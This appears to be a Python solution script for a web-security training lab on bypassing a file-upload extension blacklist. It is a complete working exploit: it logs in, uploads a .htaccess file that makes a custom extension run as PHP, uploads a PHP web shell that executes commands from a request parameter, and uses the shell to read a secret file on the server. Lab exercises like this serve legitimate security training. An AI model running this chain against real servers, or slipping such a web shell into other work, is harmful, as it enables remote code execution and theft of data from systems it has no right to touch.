# python file_upload_solution_4.py -t https://0a4f00e9037e7323826d351c002700a2.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3
import sys

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class FileUploadExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def login(self):
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {self.username} and password: {self.password}")
        data = {
            "username": self.username,
            "password": self.password,
            "csrf": csrf_token
        }

        res_post = self.session.post(login_url, data=data)
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False

    def upload_file_htaccess(self):
        print(f"\n[*] Step 2: Upload File .htaccess Config")
        account_url = f"{self.url}/my-account?id={self.username}"

        res = self.session.get(account_url)
        csrf_token = self.extract_csrf_token(res.text)

        upload_avatar_url = f"{self.url}/my-account/avatar"
        upload_avatar_data = {
            "user": self.username,
            "csrf": csrf_token
        }

        htaccess_content = "AddType application/x-httpd-php .testphp"

        file_upload = {
            "avatar": ('.htaccess', htaccess_content, "text/plain")
        }

        res_upload = self.session.post(upload_avatar_url, data=upload_avatar_data, files=file_upload)
        if res_upload.status_code == 200 and "has been uploaded" in res_upload.text:
            print(f"[+] Upload Web Shell successfully!")
            return True
        return False

    def upload_shell(self):
        print(f"\n[*] Step 3: Upload Web Shell")
        account_url = f"{self.url}/my-account?id={self.username}"

        res = self.session.get(account_url)
        csrf_token = self.extract_csrf_token(res.text)

        upload_avatar_url = f"{self.url}/my-account/avatar"
        upload_avatar_data = {
            "user": self.username,
            "csrf": csrf_token
        }

        web_shell_content = "<?php system($_REQUEST['c']); ?>"

        file_upload = {
            "avatar": ('shell.testphp', web_shell_content, "image/png")
        }

        res_upload = self.session.post(upload_avatar_url, data=upload_avatar_data, files=file_upload)
        if res_upload.status_code == 200 and "has been uploaded" in res_upload.text:
            print(f"[+] Upload Web Shell successfully!")
            return True
        return False

    def execute_command(self):
        print(f"\n[*] Step 3: Execute Command")
        raw_command = "cat /home/carlos/secret"
        url_encode_command = urllib.parse.quote(raw_command)
        
        shell_url = f"{self.url}/files/avatars/shell.testphp?c={url_encode_command}"
        res = self.session.get(shell_url)
        
        if res.status_code == 200:
            secret = res.text.strip()
            print(f"[+] Flag: {secret}")
            return secret
            
        print("[-] ERROR: Web Shell not found.")
        return None

    def submit_solution(self, flag):
        print(f"\n[*] Step 4: Submit Solution")
        submit_url = f"{self.url}/submitSolution"
        submit_data = {'answer': flag}
        
        res = self.session.post(submit_url, data=submit_data)
        if res.status_code == 200:
            print("[+] Solve Lab!")
        else:
            print("[-] Failed Submit Flag.")

def main():
    parser = argparse.ArgumentParser(description="Lab: Web shell upload via extension blacklist bypass")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--user", default="wiener", help="Username (default: wiener)")
    parser.add_argument("-p", "--password", default="peter", help="Password (default: peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = FileUploadExploit(args.target, args.user, args.password, args.proxy)

    if not exploit_bot.login():
        print("[-] Aborting: Login sequence failed.")
        sys.exit(1)

    if not exploit_bot.upload_file_htaccess():
        print("[-] Aborting: Failed to upload malicious .htaccess file.")
        sys.exit(1)

    if not exploit_bot.upload_shell():
        print("[-] Aborting: Failed to upload web shell payload.")
        sys.exit(1)

    flag = exploit_bot.execute_command()
    if not flag:
        print("[-] Aborting: Failed to execute command or retrieve the flag.")
        sys.exit(1)

    # 4. Final step
    exploit_bot.submit_solution(flag)

if __name__ == "__main__":
    main()
